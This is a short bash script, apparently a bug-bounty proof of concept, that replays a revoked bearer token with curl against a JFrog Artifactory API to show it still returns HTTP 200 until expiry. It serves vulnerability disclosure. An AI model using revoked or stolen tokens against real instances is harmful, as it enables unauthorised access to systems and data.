#!/bin/bash
# Use the (revoked) token. Run this repeatedly after revoke.sh:
# it keeps returning 200 until the token's own expiry.
# Placeholders: YOUR-INSTANCE. Token is read from /tmp/t.tok.
T=$(cat /tmp/t.tok)
curl -s -H 'User-Agent: security-researcher' -H 'X-HackerOne-Research: security-researcher' \
  -H "Authorization: Bearer $T" "$1" -o /tmp/body.txt -w '%{http_code}\n'
# e.g. ./use.sh https://YOUR-INSTANCE.jfrog.io/artifactory/api/system/version
